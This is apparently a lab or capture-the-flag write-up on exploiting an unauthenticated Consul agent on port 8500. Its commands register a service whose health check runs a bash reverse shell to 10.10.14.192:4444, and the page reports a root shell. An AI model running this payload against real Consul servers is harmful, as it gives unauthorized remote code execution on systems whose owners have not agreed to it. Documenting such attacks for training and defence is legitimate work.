---
icon: server
---

# Consul - 8500

### Discovery of Port 8500 (Consul)

Looking at the open ports, we spotted port **8500**, which corresponds to the Consul web interface.

<figure><img src="../.gitbook/assets/image (2973).png" alt=""><figcaption></figcaption></figure>

After querying `127.0.0.1:8500/ui/`, Consul version **1.19.2** is found.

```bash
curl 127.0.0.1:8500/ui/
```

<figure><img src="../.gitbook/assets/image (2974).png" alt=""><figcaption></figcaption></figure>

#### Verifying Access to the REST API

We tested Consul's REST API to see if it was accessible without authentication:

```bash
curl http://127.0.0.1:8500/v1/agent/self
```

We got a response confirming that the API was open.

### Exploitation via a Malicious Check

{% embed url="https://www.exploit-db.com/exploits/51117" %}

We registered a service with a malicious check using a bash command to open a reverse shell to our machine:

```bash
nc -lvnp 4444
```

#### Registering a service with a malicious check

Consul allows you to dynamically register services via an HTTP request. We exploit this to create a "check" which executes a bash command.

```bash
curl -X PUT http://127.0.0.1:8500/v1/agent/service/register -d '{
  "Name": "pwned",
  "ID": "pwned",
  "Check": {
    "Args": ["/bin/bash", "-c", "bash -i >& /dev/tcp/10.10.14.192/4444 0>&1"],
    "Interval": "10s"
  }
}'
```

Payload behavior:

* `Check.Args[]`: contains a bash command that opens a **reverse shell**.
* `Interval`: sets an automatic execution every 10 seconds.

By running this payload we managed to get a root shell.

<figure><img src="../.gitbook/assets/{ECA0A6E5-FC3C-4FE7-BFB8-AF9E5F0EEC6F}.png" alt=""><figcaption></figcaption></figure>
